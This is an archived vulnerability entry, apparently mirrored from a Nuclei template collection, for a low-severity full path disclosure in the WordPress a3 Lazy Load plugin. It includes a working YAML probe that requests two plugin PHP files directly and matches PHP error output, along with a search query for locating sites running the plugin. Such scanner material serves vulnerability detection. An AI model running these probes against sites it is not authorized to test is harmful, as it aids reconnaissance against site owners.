---
title: 'wp-a3-lazy-load-top-fpd: WordPress a3 Lazy Load - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress a3 Lazy Load
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-a3-lazy-load-top-fpd.yaml
biupoc_url: https://poc.biu.life/ti/QSVZ2ndefNYNvC8zsasRPNmEkxDp0c2-uGEkhV0nYXDarYjf6VtVGdpRJN7trHU9l5akYsOdKesVZUbY43VtEDpPaiAz9N9kpXQh7EnLWmmYwvaamtyGPrm4-w
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-a3-lazy-load-top-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-a3-lazy-load-full-path-disclosure_28632
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://wordpress.org/plugins/a3-lazy-load/
---

# wp-a3-lazy-load-top-fpd: WordPress a3 Lazy Load - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QSVZ2ndefNYNvC8zsasRPNmEkxDp0c2-uGEkhV0nYXDarYjf6VtVGdpRJN7trHU9l5akYsOdKesVZUbY43VtEDpPaiAz9N9kpXQh7EnLWmmYwvaamtyGPrm4-w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress a3 Lazy Load
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

WordPress Plugin a3 Lazy Load plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-a3-lazy-load-top-fpd

info:
  name: WordPress a3 Lazy Load - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin a3 Lazy Load plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/a3-lazy-load/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/a3-lazy-load"
  tags: wp,wordpress,wp-plugin,fpd,a3-lazy-load,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/a3-lazy-load/a3-lazy-load.php"
      - "{{BaseURL}}/wp-content/plugins/a3-lazy-load/admin/a3-lazy-load-admin.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:","failed to open stream")'
          - 'contains(body, "a3-lazy-load")'
          - 'status_code == 200 || status_code == 500'
        condition: and
# digest: 4b0a00483046022100a8055a479e91a5cad077a9c6d3eae8ddccc2f5fa423a0a0b210cb5c06063e7b5022100c3e841a5c572aad6350c40b271fc29bf7ce77ec7215f05731c5a9400f0840497:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-a3-lazy-load-top-fpd-wordpress-a3-lazy-load-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-a3-lazy-load-top-fpd-wordpress-a3-lazy-load-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-a3-lazy-load-top-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-a3-lazy-load-full-path-disclosure_28632
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://wordpress.org/plugins/a3-lazy-load/
